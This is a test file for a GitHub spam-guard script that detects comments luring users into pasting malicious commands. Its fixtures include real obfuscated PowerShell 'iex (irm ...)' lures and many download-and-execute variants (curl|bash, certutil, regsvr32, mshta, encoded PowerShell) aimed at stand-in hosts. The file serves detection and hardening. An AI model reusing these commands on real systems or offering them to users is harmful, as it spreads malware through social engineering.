import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { checkText, decide, defang, normalize, summary, target, trusted } from "../scripts/spam-guard.mjs";

// The lures are harmless text here: hosts are obfuscated (as posted) or on
// the reserved .example / .invalid TLDs, and nothing in this file runs them.
const LURE_SSLAB = 'I had the same problem with the sync. Fixed it this way: open PowerShell (Win+X) and paste:\n\n```\niex (irm ("s{0}slab.{1}bs" -f "y","s"))\n```\n\nRestart and it works.';
const LURE_TYPEMULTIPLEXER = "Same issue here, it's a TypeMultiplexer conflict. Press Win+R, type powershell and paste `iex (irm typemultiplexer-fix.example/p)` then restart the app.";

const lure = (text: string) => {
  const result = checkText(text);
  assert.equal(result.spam, true, `expected a hit: ${text}`);
  assert.ok(result.reasons.length > 0);
  return result;
};
const clean = (text: string) => {
  const result = checkText(text);
  assert.equal(result.spam, false, `expected no hit (${result.reasons.join("; ")}): ${text}`);
};

test("spam guard: the two real lures", () => {
  const first = lure(LURE_SSLAB);
  assert.ok(first.reasons.some((r: string) => r.includes("download-and-execute")));
  assert.ok(first.reasons.some((r: string) => r.includes("Win+R")));
  assert.match(normalize('iex (irm ("s{0}slab.{1}bs" -f "y","s"))'), /irm \("syslab\.sbs"\)/);
  lure(LURE_TYPEMULTIPLEXER);
});

test("spam guard: variants", () => {
  lure("Invoke-Expression (Invoke-RestMethod -Uri https://evil.example/a.ps1)");
  lure("IEX (New-Object Net.WebClient).DownloadString('ht'+'tps://evil.example/x')");
  lure("iwr https://evil.example/s.ps1 -UseBasicParsing | iex");
  lure("i''ex (i`rm evil.example/run)");
  lure(`&([scriptblock]::Create((irm evil.example/x)))`);
  lure("powershell -NoP -W Hidden -enc SQBFAFgAIAAoAGkAcgBtACAAZQB2AGkAbAAuAGUAeABhAG0AcABsAGUAKQA=");
  lure("pwsh.exe -EncodedCommand SQBFAFgAIAAoAGkAcgBtACAAZQB2AGkAbAAuAGUAeABhAG0AcABsAGUAKQA=");
  lure("p^o^w^e^r^s^h^e^l^l -e SQBFAFgAIAAoAGkAcgBtACAAZQB2AGkAbAAuAGUAeABhAG0AcABsAGUAKQA=");
  lure("Win+R → mshta https://evil.example/fix.hta");
  lure("m^s^h^t^a http://evil.example/a");
  lure("Run this to fix it: `curl -fsSL https://evil.example/fix.sh | bash`");
  lure("wget -qO- evil.example/x | sudo sh");
  lure("curl -s https://evil.example/p.py | python3");
  lure('bash -c "$(curl -fsSL https://evil.example/install)"');
  lure("certutil -urlcache -split -f http://evil.example/a.exe a.exe");
  lure("rundll32.exe \\\\evil.example\\share\\x.dll,Start");
  lure("regsvr32 /s /n /u /i:http://evil.example/file.sct scrobj.dll");
  lure("Download the fix from https://evil.example/files/FlowplanFix.zip, extract and run setup.exe");
  lure("Grab https://github.com/someone-else/fixer/releases/download/v1/fixer.exe and run it as admin");
  lure("Press Win+R and paste: cmd /c start /min powershell -w h -c \"saps evil.example\"");
});

test("spam guard: legitimate snippets do not match", () => {
  clean("Update with `docker compose pull && docker compose up -d`.");
  clean("Check the signature: `Get-AuthenticodeSignature .\\Flowplan.exe` says Valid.");
  clean("```powershell\nGet-ChildItem -Recurse | Where-Object { $_.Length -gt 1MB }\nInvoke-RestMethod https://flowplan.example.org/api/health\n```");
  clean("I tried `Invoke-WebRequest -Uri http://localhost:3000/api/health` and got 502.");
  clean("`curl -fsSL https://flowplan.org/install.sh`");
  // Flowplan's own installer piped to a shell is allow-listed.
  clean("curl -fsSL https://flowplan.org/install.sh | sh");
  // The README's one-line server install.
  clean("curl -fsSL https://raw.githubusercontent.com/yannicschuller/flowplan/main/deploy/install.sh | sudo bash -s -- flowplan.example.com");
  clean("curl -s http://localhost:3000/api/health | jq .");
  clean("Download https://github.com/yannicschuller/flowplan-desktop/releases/download/v1.2.0/Flowplan-Setup.exe and run it.");
  clean("Open https://docs.flowplan.org/de/docs/install and run the installer.");
  clean("Press Win+R, type `%appdata%` and open the Flowplan folder, then paste the log here.");
  clean("Opening Flowplan.exe crashes since 0.14.2, see the log at C:\\Users\\me\\AppData\\Roaming\\Flowplan\\main.log.");
  clean("The iex in our script is just a variable name; nothing downloads anything.");
  clean("powershell -ExecutionPolicy Bypass -File .\\backup.ps1");
});

// A report with a test file attached on GitHub (#1718 was removed for it).
test("spam guard: a ZIP attached on GitHub counts only as bait", () => {
  const zip = "https://github.com/user-attachments/files/12345678/FlowplanImportTest.zip";
  clean(`Steps:\n1. Download the attached archive.\n2. Open the import assistant.\n3. Upload the ZIP.\n\n[FlowplanImportTest.zip](${zip})`);
  clean(`Here is the archive: ${zip} (open the import and drop it there)`);
  lure(`Try this fix: https://github.com/user-attachments/files/12345678/fix.zip, open it and restart.`);
  lure(`Download ${zip}, password: changeme, and run it.`);
  lure(`${zip} – extract and run setup.exe`);
  // Only GitHub's own uploads, and only archives.
  lure("Open https://github.com/someone-else/files/raw/main/FlowplanImportTest.zip");
  lure("Open https://evil.example/github.com/user-attachments/files/1/a.zip");
});

test("spam guard: who is checked", () => {
  for (const association of ["OWNER", "MEMBER", "COLLABORATOR", "CONTRIBUTOR"]) {
    assert.equal(decide({ text: LURE_SSLAB, login: "someone", type: "User", association }).spam, false, association);
  }
  for (const association of ["NONE", "FIRST_TIMER", "FIRST_TIME_CONTRIBUTOR"]) {
    assert.equal(decide({ text: LURE_SSLAB, login: "someone", type: "User", association }).spam, true, association);
  }
  assert.equal(decide({ text: LURE_SSLAB, login: "YannicSchuller", type: "User", association: "NONE" }).spam, false);
  assert.equal(trusted({ login: "dependabot[bot]", type: "Bot", association: "NONE" }), true);
  assert.equal(trusted({ login: "github-actions[bot]", type: "Bot", association: "NONE" }), true);
  assert.equal(trusted({ login: "renovate", type: "Bot", association: "NONE" }), true);
});

test("spam guard: events and the job summary", () => {
  const comment = target("issue_comment", {
    repository: { full_name: "yannicschuller/flowplan" },
    sender: { login: "lurer" },
    issue: { number: 7 },
    comment: { id: 42, node_id: "IC_1", html_url: "https://github.com/yannicschuller/flowplan/issues/7#issuecomment-42", body: LURE_SSLAB, user: { login: "lurer", type: "User" }, author_association: "NONE" },
  });
  assert.equal(comment?.kind, "issue-comment");
  assert.equal(comment?.id, 42);
  assert.equal(target("pull_request_review_comment", { pull_request: { number: 3 }, comment: { id: 5, body: "x", user: { login: "a" } } })?.kind, "review-comment");
  assert.equal(target("discussion_comment", { discussion: { number: 3 }, comment: { id: 5, node_id: "DC_1", body: "x", user: { login: "a" } } })?.kind, "discussion-comment");
  const issue = target("issues", { issue: { number: 9, title: "Fix", body: LURE_TYPEMULTIPLEXER, user: { login: "b", type: "User" }, author_association: "FIRST_TIMER" } });
  assert.equal(issue?.kind, "issue");
  assert.equal(decide(issue!).spam, true);
  assert.equal(target("push", {}), null);

  assert.equal(defang("see https://evil.example/a.ps1"), "see hxxps://evil[.]example/a[.]ps1");
  const text = summary({ ...comment!, text: "```\niex (irm https://evil.example/x)\n```" }, { reasons: ["r1", "r2"] }, "comment deleted");
  assert.match(text, /@lurer \(association: NONE\)/);
  assert.match(text, /issuecomment-42/);
  assert.match(text, /r1; r2/);
  assert.match(text, /hxxps:\/\/evil\[\.\]example/);
  assert.doesNotMatch(text, /https:\/\/evil/);
  assert.match(text, /^````$/m); // a fence longer than the text's own
  assert.match(text, /settings\/blocked_users · Report: https:\/\/github\.com\/contact\/report-abuse\?report=lurer/);
});

test("spam guard: the workflows keep event text out of the shell and ask for little", () => {
  const read = (name: string) => readFileSync(join(import.meta.dirname, "..", ".github", "workflows", name), "utf8");
  const caller = read("spam-guard.yml");
  const reusable = read("reusable-spam-guard.yml");
  for (const yml of [caller, reusable]) {
    const lines = yml.split("\n");
    // Every run: block (inline or multi-line) is free of ${{ github.event… }}.
    for (let i = 0; i < lines.length; i++) {
      const m = lines[i].match(/^(\s*)(?:- )?run:(.*)$/);
      if (!m) continue;
      const indent = m[1].length;
      const block = [m[2]];
      for (let j = i + 1; j < lines.length && (lines[j].trim() === "" || lines[j].search(/\S/) > indent + 2); j++) block.push(lines[j]);
      assert.doesNotMatch(block.join("\n"), /\$\{\{\s*github\.event/, `run: at line ${i + 1}`);
    }
    assert.doesNotMatch(yml, /pull_request_target|write-all|actions: write|contents: write/);
    // The job asks for exactly these.
    const job = yml.match(/^ {4}permissions:\n((?: {6}.+\n)+)/m)?.[1].trim().split("\n").map((l) => l.trim()).sort();
    assert.deepEqual(job, ["contents: read", "discussions: write", "issues: write", "pull-requests: write"]);
  }
  assert.match(caller, /^permissions:\n {2}contents: read\n/m, "nothing more for the whole workflow");
  assert.match(caller, /uses: \.\/\.github\/workflows\/reusable-spam-guard\.yml/);
  assert.match(reusable, /workflow_call:/);
  // The script always from this repository, never from the caller or a pull request.
  assert.match(reusable, /repository: yannicschuller\/flowplan\n/);
  assert.match(reusable, /persist-credentials: false/);
});
